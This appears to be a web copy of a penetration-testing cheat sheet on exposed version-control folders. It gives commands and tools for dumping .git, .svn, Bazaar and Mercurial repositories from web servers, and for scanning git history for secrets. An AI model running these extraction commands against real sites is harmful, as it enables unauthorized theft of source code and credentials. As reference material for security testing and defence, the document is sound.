# Insecure Source Code Management

Source page: https://hexbrainai.com/payloads/Insecure%20Source%20Code%20Management

## Bazaar

> Bazaar  (also known as bzr ) is a free, distributed version control system (DVCS) that helps you track project history over time and collaborate seamlessly with others. Developed by Canonical, Bazaar emphasizes ease of use, a flexible workflow, and rich features to cater to both individual developers and large teams.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Bazaar.md#bazaar

## Tools > rip-bzr.pl

- kost/dvcs-ripper/rip-bzr.pl powershell Copy docker run --rm -it -v /path/to/host/work:/work:rw k0st/alpine-dvcs-ripper rip-bzr.pl -v -u

Sources:
- https://raw.githubusercontent.com/kost/dvcs-ripper/master/rip-bzr.pl
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Bazaar.md#rip-bzrpl

## Tools > bzr_dumper

- SeahunOh/bzr_dumper

powershell
14 lines
Copy

```
python3 dumper.py -u "http://127.0.0.1:5000/" -o source
Created a standalone tree (format: 2a)
[!] Target : http://127.0.0.1:5000/
[+] Start.
[+] GET repository/pack-names
[+] GET README
[+] GET checkout/dirstate
[+] GET checkout/views
[+] GET branch/branch.conf
[+] GET branch/format
[+] GET branch/last-revision
[+] GET branch/tag
[+] GET b'154411f0f33adc3ff8cfb3d34209cbd1'
[*] Finish
```

powershell
4 lines
Copy

```
bzr revert
 N  application.py
 N  database.py
 N  static/
```

Sources:
- https://github.com/SeahunOh/bzr_dumper
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Bazaar.md#bzr_dumper

## Methodology

The following examples will create either a copy of the .git or a copy of the current commit.

Check for the following files, if they exist you can extract the .git folder.

- .git/config
- .git/HEAD
- .git/logs/HEAD

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#methodology

## Methodology > Recovering file contents from .git/logs/HEAD

- Check for 403 Forbidden or directory listing to find the /.git/ directory
- Git saves all information in .git/logs/HEAD (try lowercase head too) powershell 4 lines Copy 1 2 3 4 0000000000000000000000000000000000000000 15ca375e54f056a576905b41a417b413c57df6eb root <root@dfc2eabdf236.(none)> 1455532500 +0000 clone: from https://github.com/fermayo/hello-world-lamp.git 15ca375e54f056a576905b41a417b413c57df6eb 26e35470d38c4d6815bc4426a862d5399f04865c Michael < [email protected] > 1489390329 +0000 commit: Initial. 26e35470d38c4d6815bc4426a862d5399f04865c 6b4131bb3b84e9446218359414d636bda782d097 Michael < [email protected] > 1489390330 +0000 commit: Whoops! Remove flag. 6b4131bb3b84e9446218359414d636bda782d097 a48ee6d6ca840b9130fbaa73bbf55e9e730e4cfd Michael < [email protected] > 1489390332 +0000 commit: Prevent directory listing.
- Access the commit using the hash powershell 18 lines Copy 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 # create an empty .git repository git init test cd test/.git # download the file wget http://web.site/.git/objects/26/e35470d38c4d6815bc4426a862d5399f04865c # first byte for subdirectory, remaining bytes for filename mkdir .git/object/26 mv e35470d38c4d6815bc4426a862d5399f04865c .git/objects/26/ # display the file git cat-file -p 26e35470d38c4d6815bc4426a862d5399f04865c tree 323240a3983045cdc0dec2e88c1358e7998f2e39 parent 15ca375e54f056a576905b41a417b413c57df6eb author Michael < [email protected] > 1489390329 +0000 committer Michael < [email protected] > 1489390329 +0000 Initial.
- Access the tree 323240a3983045cdc0dec2e88c1358e7998f2e39 powershell 10 lines Copy 1 2 3 4 5 6 7 8 9 10 wget http://web.site/.git/objects/32/3240a3983045cdc0dec2e88c1358e7998f2e39 mkdir .git/object/32 mv 3240a3983045cdc0dec2e88c1358e7998f2e39 .git/objects/32/ git cat-file -p 323240a3983045cdc0dec2e88c1358e7998f2e39 040000 tree bd083286051cd869ee6485a3046b9935fbd127c0 css 100644 blob cb6139863967a752f3402b3975e97a84d152fd8f flag.txt 040000 tree 14032aabd85b43a058cfc7025dd4fa9dd325ea97 fonts 100644 blob a7f8a24096d81887483b5f0fa21251a7eefd0db1 index.html 040000 tree 5df8b56e2ffd07b050d6b6913c72aec44c8f39d8 js
- Read the data (flag.txt) powershell 4 lines Copy 1 2 3 4 wget http://web.site/.git/objects/cb/6139863967a752f3402b3975e97a84d152fd8f mkdir .git/object/cb mv 6139863967a752f3402b3975e97a84d152fd8f .git/objects/32/ git cat-file -p cb6139863967a752f3402b3975e97a84d152fd8f

Sources:
- https://hexbrainai.com/cdn-cgi/l/email-protection
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#recovering-file-contents-from-gitlogshead

## Methodology > Recovering file contents from .git/index

Use the git index file parser
https://pypi.python.org/pypi/gin
(python3).

powershell
2 lines
Copy

```
pip3 install gin
gin ~/git-repo/.git/index
```

Recover name and sha1 hash of every file listed in the index, and use the same process above to recover the file.

powershell
6 lines
Copy

```
$ gin .git/index | egrep -e "name|sha1"
name = AWS Amazon Bucket S3/README.md
sha1 = 862a3e58d138d6809405aa062249487bee074b98

name = CRLF injection/README.md
sha1 = d7ef4d77741c38b6d3806e0c6a57bf1090eec141
```

Sources:
- https://pypi.python.org/pypi/gin
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#recovering-file-contents-from-gitindex

## Tools > Automatic recovery > git-dumper.py

- arthaud/git-dumper

powershell
2 lines
Copy

```
pip install -r requirements.txt
./git-dumper.py http://web.site/.git ~/website
```

Sources:
- https://github.com/arthaud/git-dumper
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#git-dumperpy

## Tools > Automatic recovery > diggit.py

- bl4de/security-tools/diggit

powershell
2 lines
Copy

```
./diggit.py -u remote_git_repo -t temp_folder -o object_hash [-r=True]
./diggit.py -u http://web.site -t /path/to/temp/folder/ -o d60fbeed6db32865a1f01bb9e485755f085f51c1
```

-u
is remote path, where .git folder exists
-t
is path to local folder with dummy Git repository and where blob content (files) are saved with their real names (
cd /path/to/temp/folder && git init
)
-o
is a hash of particular Git object to download

Sources:
- https://github.com/bl4de/security-tools/
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#diggitpy

## Tools > Automatic recovery > GoGitDumper

- c-sto/gogitdumper

powershell
4 lines
Copy

```
go get github.com/c-sto/gogitdumper
gogitdumper -u http://web.site/.git/ -o yourdecideddir/.git/
git log
git checkout
```

Sources:
- https://github.com/c-sto/gogitdumper
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#gogitdumper

## Tools > Automatic recovery > rip-git

- kost/dvcs-ripper

powershell
9 lines
Copy

```
perl rip-git.pl -v -u "http://web.site/.git/"

git cat-file -p 07603070376d63d911f608120eb4b5489b507692
tree 5dae937a49acc7c2668f5bcde2a9fd07fc382fe2
parent 15ca375e54f056a576905b41a417b413c57df6eb
author Michael <[email protected]> 1489389105 +0000
committer Michael <[email protected]> 1489389105 +0000

git cat-file -p 5dae937a49acc7c2668f5bcde2a9fd07fc382fe2
```

Sources:
- https://github.com/kost/dvcs-ripper
- https://hexbrainai.com/cdn-cgi/l/email-protection
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#rip-git

## Tools > Automatic recovery > GitHack

- lijiejie/GitHack

powershell
Copy

```
GitHack.py http://web.site/.git/
```

Sources:
- https://github.com/lijiejie/GitHack
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#githack

## Tools > Automatic recovery > GitTools

- internetwache/GitTools

powershell
2 lines
Copy

```
./gitdumper.sh http://target.tld/.git/ /tmp/destdir
git checkout -- .
```

Sources:
- https://github.com/internetwache/GitTools
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#gittools

## Tools > Harvesting secrets > noseyparker

> praetorian-inc/noseyparker
> - Nosey Parker is a command-line tool that finds secrets and sensitive information in textual data and Git history.

ps1
5 lines
Copy

```
git clone https://github.com/trufflesecurity/test_keys
docker run -v "$PWD":/scan ghcr.io/praetorian-inc/noseyparker:latest scan --datastore datastore.np ./test_keys/
docker run -v "$PWD":/scan ghcr.io/praetorian-inc/noseyparker:latest report --color always
noseyparker scan --datastore np.noseyparker --git-url https://github.com/praetorian-inc/noseyparker
noseyparker scan --datastore np.noseyparker --github-user octocat
```

Sources:
- https://github.com/praetorian-inc/noseyparker
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#noseyparker

## Tools > Harvesting secrets > trufflehog

> Searches through git repositories for high entropy strings and secrets, digging deep into commit history.

powershell
2 lines
Copy

```
pip install truffleHog
truffleHog --regex --entropy=False https://github.com/trufflesecurity/trufflehog.git
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#trufflehog

## Tools > Harvesting secrets > Yar

> Searches through users/organizations git repositories for secrets either by regex, entropy or both. Inspired by the infamous truffleHog.

powershell
2 lines
Copy

```
go get github.com/nielsing/yar # https://github.com/nielsing/yar
yar -o orgname --both
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#yar

## Tools > Harvesting secrets > Gitrob

> Gitrob is a tool to help find potentially sensitive files pushed to public repositories on Github. Gitrob will clone repositories belonging to a user or organization down to a configurable depth and iterate through the commit history and flag files that match signatures for potentially sensitive files.

powershell
3 lines
Copy

```
go get github.com/michenriksen/gitrob # https://github.com/michenriksen/gitrob
export GITROB_ACCESS_TOKEN=deadbeefdeadbeefdeadbeefdeadbeefdeadbeef
gitrob [options] target [target2] ... [targetN]
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#gitrob

## Tools > Harvesting secrets > Gitleaks

> Gitleaks provides a way for you to find unencrypted secrets and other unwanted data types in git source code repositories.

- Run gitleaks against a public repository powershell Copy docker run --rm --name=gitleaks zricethezav/gitleaks -v -r https://github.com/zricethezav/gitleaks.git
- Run gitleaks against a local repository already cloned into /tmp/ powershell Copy docker run --rm --name=gitleaks -v /tmp/:/code/ zricethezav/gitleaks -v --repo-path=/code/gitleaks
- Run gitleaks against a specific Github Pull request powershell Copy docker run --rm --name=gitleaks -e GITHUB_TOKEN={your token} zricethezav/gitleaks --github-pr=https://github.com/owner/repo/pull/9000

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Git.md#gitleaks

## Mercurial

> Mercurial  (also known as hg  from the chemical symbol for mercury) is a distributed version control system (DVCS) designed for efficiency and scalability. Developed by Matt Mackall and first released in 2005, Mercurial is known for its speed, simplicity, and ability to handle large codebases.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Mercurial.md#mercurial

## Tools > rip-hg.pl

- kost/dvcs-ripper/master/rip-hg.pl - Rip web accessible (distributed) version control systems: SVN/GIT/HG... powershell Copy docker run --rm -it -v /path/to/host/work:/work:rw k0st/alpine-dvcs-ripper rip-hg.pl -v -u

Sources:
- https://raw.githubusercontent.com/kost/dvcs-ripper/master/rip-hg.pl
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Mercurial.md#rip-hgpl

## Overview

> Insecure Source Code Management (SCM) can lead to several critical vulnerabilities in web applications and services. Developers often rely on SCM systems like Git and Subversion (SVN) to manage their source code versions. However, poor security practices, such as leaving .git and .svn folders in production environments exposed to the internet, can pose significant risks.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/README.md#insecure-source-code-management

## Methodology

Exposing the version control system folders on a web server can lead to severe security risks, including:

- Source Code Leaks : Attackers can download the entire source code repository, gaining access to the application's logic.
- Sensitive Information Exposure : Embedded secrets, configuration files, and credentials might be present within the codebase.
- Commit History Exposure : Attackers can view past changes, revealing sensitive information that might have been previously exposed and later mitigated.

The first step is to gather information about the target application. This can be done using various web reconnaissance tools and techniques.

- Manual Inspection : Check URLs manually by navigating to common SCM paths. Git: http://target.com/.git/ SVN: http://target.com/.svn/
- Automated Tools : Refer to the page related to the specific technology.

Once a potential SCM folder is identified, check the HTTP response codes and contents. You might need to bypass
.htaccess
or Reverse Proxy rules.

The NGINX rule below returns a
403 (Forbidden)
response instead of
404 (Not Found)
when hitting the
/.git
endpoint.

ps1
3 lines
Copy

```
location /.git {
  deny all;
}
```

For example in Git, the exploitation technique doesn't require to list the content of the
.git
folder (
http://target.com/.git/
), the data extraction can still be conducted when files can be read.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/README.md#methodology

## Subversion

> Subversion  (often abbreviated as SVN) is a centralized version control system (VCS) that has been widely used in the software development industry. Originally developed by CollabNet Inc. in 2000, Subversion was designed to be an improved version of CVS (Concurrent Versions System) and has since gained significant traction for its robustness and reliability.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Subversion.md#subversion

## Tools

- anantshri/svn-extractor - Simple script to extract all web resources by means of .SVN folder exposed over network. powershell Copy python svn-extractor.py --url "url with .svn available"

Sources:
- https://github.com/anantshri/svn-extractor
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Subversion.md#tools

## Methodology

powershell
Copy

```
curl http://blog.domain.com/.svn/text-base/wp-config.php.svn-base
```

1. Download the svn database from http://server/path_to_vulnerable_site/.svn/wc.db powershell Copy INSERT INTO "NODES" VALUES(1,'trunk/test.txt',0,'trunk',1,'trunk/test.txt',2,'normal',NULL,NULL,'file',X'2829',NULL,'$sha1$945a60e68acc693fcb74abadb588aac1a9135f62',NULL,2,1456056344886288,'bl4de',38,1456056261000000,NULL,NULL);
2. Download interesting files remove $sha1$ prefix add .svn-base postfix use first byte from hash as a subdirectory of the pristine/ directory ( 94 in this case) create complete path, which will be: http://server/path_to_vulnerable_site/.svn/pristine/94/945a60e68acc693fcb74abadb588aac1a9135f62.svn-base

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Source%20Code%20Management/Subversion.md#methodology
